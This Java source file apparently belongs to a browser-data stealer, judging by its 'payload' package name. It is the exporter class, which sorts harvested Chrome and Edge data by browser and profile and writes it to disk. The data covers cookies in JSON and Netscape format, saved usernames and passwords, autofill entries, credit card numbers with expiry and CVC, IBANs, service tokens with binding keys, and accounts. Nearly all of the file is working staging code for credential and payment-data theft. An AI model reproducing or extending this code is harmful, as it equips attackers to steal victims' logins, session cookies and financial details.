package dev.jbootstrap.payload.browser;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Set;
import java.util.stream.Collectors;

import dev.jbootstrap.payload.api.Json;

/**
 * Export layout (xaitax-style):
 * <pre>
 *   Chrome/Default/cookies.json …
 *   Edge/Profile 1/passwords.json …
 *   summary.json
 * </pre>
 */
final class ChromeDataExporter {

    private ChromeDataExporter() {}

    static Path export(
            Path dir,
            List<ChromeCdpClient.Cookie> cookies,
            List<ChromeSqliteReader.AutofillEntry> autofill,
            List<ChromeSqliteReader.PasswordEntry> passwords,
            List<ChromeSqliteReader.CardEntry> cards,
            List<ChromeSqliteReader.IbanEntry> ibans,
            List<ChromeSqliteReader.TokenEntry> tokens,
            List<ChromeAccountsReader.Account> accounts,
            List<String> browserNames) throws IOException {
        Files.createDirectories(dir);

        Set<String> browsers = new LinkedHashSet<>(browserNames);
        cookies.stream().map(ChromeCdpClient.Cookie::browser).filter(s -> s != null && !s.isBlank())
                .forEach(browsers::add);

        for (String browser : browsers) {
            Path browserDir = dir.resolve(sanitize(browser));
            Files.createDirectories(browserDir);

            Set<String> profiles = new LinkedHashSet<>();
            cookies.stream().filter(c -> browser.equals(c.browser())).map(ChromeCdpClient.Cookie::profile)
                    .filter(s -> s != null && !s.isBlank()).forEach(profiles::add);
            passwords.stream().filter(p -> browser.equals(p.browser())).map(ChromeSqliteReader.PasswordEntry::profile)
                    .filter(s -> s != null && !s.isBlank()).forEach(profiles::add);
            autofill.stream().filter(a -> browser.equals(a.browser())).map(ChromeSqliteReader.AutofillEntry::profile)
                    .filter(s -> s != null && !s.isBlank()).forEach(profiles::add);
            accounts.stream().filter(a -> browser.equals(a.browser())).map(ChromeAccountsReader.Account::profile)
                    .filter(s -> s != null && !s.isBlank()).forEach(profiles::add);

            if (profiles.isEmpty()) {
                profiles.add("Default");
            }

            for (String profile : profiles) {
                Path profDir = browserDir.resolve(sanitize(profile));
                Files.createDirectories(profDir);

                List<ChromeCdpClient.Cookie> pc = cookies.stream()
                        .filter(c -> browser.equals(c.browser()) && profile.equals(c.profile()))
                        .collect(Collectors.toList());
                List<ChromeSqliteReader.AutofillEntry> pa = autofill.stream()
                        .filter(a -> browser.equals(a.browser()) && profile.equals(a.profile()))
                        .collect(Collectors.toList());
                List<ChromeSqliteReader.PasswordEntry> pp = passwords.stream()
                        .filter(p -> browser.equals(p.browser()) && profile.equals(p.profile()))
                        .collect(Collectors.toList());
                List<ChromeSqliteReader.CardEntry> pCards = cards.stream()
                        .filter(c -> browser.equals(c.browser()) && profile.equals(c.profile()))
                        .collect(Collectors.toList());
                List<ChromeSqliteReader.IbanEntry> pIbans = ibans.stream()
                        .filter(i -> browser.equals(i.browser()) && profile.equals(i.profile()))
                        .collect(Collectors.toList());
                List<ChromeSqliteReader.TokenEntry> pTokens = tokens.stream()
                        .filter(t -> browser.equals(t.browser()) && profile.equals(t.profile()))
                        .collect(Collectors.toList());
                List<ChromeAccountsReader.Account> pAcc = accounts.stream()
                        .filter(a -> browser.equals(a.browser()) && profile.equals(a.profile()))
                        .collect(Collectors.toList());

                write(profDir, "cookies.json", cookiesJson(pc));
                write(profDir, "cookies.txt", cookiesNetscape(pc));
                write(profDir, "passwords.json", passwordsJson(pp));
                write(profDir, "autofill.json", autofillJson(pa));
                write(profDir, "cards.json", cardsJson(pCards));
                write(profDir, "iban.json", ibanJson(pIbans));
                write(profDir, "tokens.json", tokensJson(pTokens));
                write(profDir, "accounts.json", ChromeAccountsReader.toJson(pAcc));
            }
        }

        write(dir, "summary.json", summaryJson(browserNames, cookies, autofill, passwords, cards, ibans, tokens));
        return dir;
    }

    private static void write(Path dir, String name, String content) throws IOException {
        Files.writeString(dir.resolve(name), content, StandardCharsets.UTF_8);
    }

    private static String sanitize(String name) {
        if (name == null || name.isBlank()) {
            return "Unknown";
        }
        return name.replaceAll("[\\\\/:*?\"<>|]", "_");
    }

    private static String summaryJson(
            List<String> browsers,
            List<ChromeCdpClient.Cookie> cookies,
            List<ChromeSqliteReader.AutofillEntry> autofill,
            List<ChromeSqliteReader.PasswordEntry> passwords,
            List<ChromeSqliteReader.CardEntry> cards,
            List<ChromeSqliteReader.IbanEntry> ibans,
            List<ChromeSqliteReader.TokenEntry> tokens) {
        StringBuilder sb = new StringBuilder(512);
        sb.append('{');
        sb.append("\"browsers\":[");
        for (int i = 0; i < browsers.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            String b = browsers.get(i);
            long c = cookies.stream().filter(x -> b.equals(x.browser())).count();
            long p = passwords.stream().filter(x -> b.equals(x.browser())).count();
            long a = autofill.stream().filter(x -> b.equals(x.browser())).count();
            long card = cards.stream().filter(x -> b.equals(x.browser())).count();
            long tok = tokens.stream().filter(x -> b.equals(x.browser())).count();
            sb.append('{');
            sb.append(Json.stringField("name", b)).append(',');
            sb.append(Json.longField("cookies", c)).append(',');
            sb.append(Json.longField("passwords", p)).append(',');
            sb.append(Json.longField("autofill", a)).append(',');
            sb.append(Json.longField("cards", card)).append(',');
            sb.append(Json.longField("tokens", tok));
            sb.append('}');
        }
        sb.append("],");
        sb.append(Json.intField("cookies", cookies.size())).append(',');
        sb.append(Json.intField("passwords", passwords.size())).append(',');
        sb.append(Json.intField("autofill", autofill.size())).append(',');
        sb.append(Json.intField("cards", cards.size())).append(',');
        sb.append(Json.intField("ibans", ibans.size())).append(',');
        sb.append(Json.intField("tokens", tokens.size()));
        sb.append('}');
        return sb.toString();
    }

    private static String cookiesJson(List<ChromeCdpClient.Cookie> cookies) {
        StringBuilder sb = new StringBuilder(Math.max(256, cookies.size() * 96));
        sb.append('[');
        for (int i = 0; i < cookies.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeCdpClient.Cookie c = cookies.get(i);
            boolean hostOnly = CookieNetscape.isHostOnly(c.domain(), c.name());
            sb.append('{');
            sb.append(Json.stringField("browser", nz(c.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(c.profile()))).append(',');
            sb.append(Json.stringField("domain", c.domain())).append(',');
            sb.append(Json.stringField("name", c.name())).append(',');
            sb.append(Json.stringField("value", c.value())).append(',');
            sb.append(Json.stringField("path", c.path())).append(',');
            sb.append(Json.longField("expires", c.expires())).append(',');
            sb.append(Json.boolField("secure", c.secure())).append(',');
            sb.append(Json.boolField("httpOnly", c.httpOnly())).append(',');
            sb.append(Json.stringField("sameSite", nz(c.sameSite()))).append(',');
            sb.append(Json.boolField("hostOnly", hostOnly)).append(',');
            sb.append(Json.boolField("session", c.expires() <= 0));
            sb.append('}');
        }
        sb.append(']');
        return sb.toString();
    }

    private static String cookiesNetscape(List<ChromeCdpClient.Cookie> cookies) {
        return CookieNetscape.format(cookies);
    }

    private static String passwordsJson(List<ChromeSqliteReader.PasswordEntry> passwords) {
        StringBuilder sb = new StringBuilder(Math.max(256, passwords.size() * 80));
        sb.append('[');
        for (int i = 0; i < passwords.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.PasswordEntry p = passwords.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(p.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(p.profile()))).append(',');
            sb.append(Json.stringField("url", p.url())).append(',');
            sb.append(Json.stringField("username", p.username())).append(',');
            sb.append(Json.stringField("password", p.password())).append(',');
            sb.append(Json.boolField("encrypted", p.encrypted())).append(',');
            sb.append(Json.stringField("note", p.note()));
            sb.append('}');
        }
        sb.append(']');
        return sb.toString();
    }

    private static String autofillJson(List<ChromeSqliteReader.AutofillEntry> autofill) {
        StringBuilder sb = new StringBuilder(Math.max(256, autofill.size() * 48));
        sb.append('[');
        for (int i = 0; i < autofill.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.AutofillEntry a = autofill.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(a.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(a.profile()))).append(',');
            sb.append(Json.stringField("name", a.name())).append(',');
            sb.append(Json.stringField("value", a.value())).append(',');
            sb.append(Json.intField("count", a.count()));
            sb.append('}');
        }
        sb.append(']');
        return sb.toString();
    }

    private static String cardsJson(List<ChromeSqliteReader.CardEntry> cards) {
        StringBuilder sb = new StringBuilder(Math.max(128, cards.size() * 64));
        sb.append('[');
        for (int i = 0; i < cards.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.CardEntry c = cards.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(c.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(c.profile()))).append(',');
            sb.append(Json.stringField("name", c.name())).append(',');
            sb.append(Json.intField("month", c.month())).append(',');
            sb.append(Json.intField("year", c.year())).append(',');
            sb.append(Json.stringField("number", c.number())).append(',');
            sb.append(Json.stringField("cvc", c.cvc()));
            sb.append('}');
        }
        sb.append(']');
        return sb.toString();
    }

    private static String ibanJson(List<ChromeSqliteReader.IbanEntry> ibans) {
        StringBuilder sb = new StringBuilder(Math.max(64, ibans.size() * 48));
        sb.append('[');
        for (int i = 0; i < ibans.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.IbanEntry e = ibans.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(e.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(e.profile()))).append(',');
            sb.append(Json.stringField("nickname", e.nickname())).append(',');
            sb.append(Json.stringField("iban", e.iban()));
            sb.append('}');
        }
        sb.append(']');
        return sb.toString();
    }

    private static String tokensJson(List<ChromeSqliteReader.TokenEntry> tokens) {
        StringBuilder sb = new StringBuilder(Math.max(128, tokens.size() * 64));
        sb.append('[');
        for (int i = 0; i < tokens.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            ChromeSqliteReader.TokenEntry t = tokens.get(i);
            sb.append('{');
            sb.append(Json.stringField("browser", nz(t.browser()))).append(',');
            sb.append(Json.stringField("profile", nz(t.profile()))).append(',');
            sb.append(Json.stringField("service", t.service())).append(',');
            sb.append(Json.stringField("token", t.token())).append(',');
            sb.append(Json.stringField("binding_key", t.bindingKey()));
            sb.append('}');
        }
        sb.append(']');
        return sb.toString();
    }

    private static String nz(String s) {
        return s == null ? "" : s;
    }
}
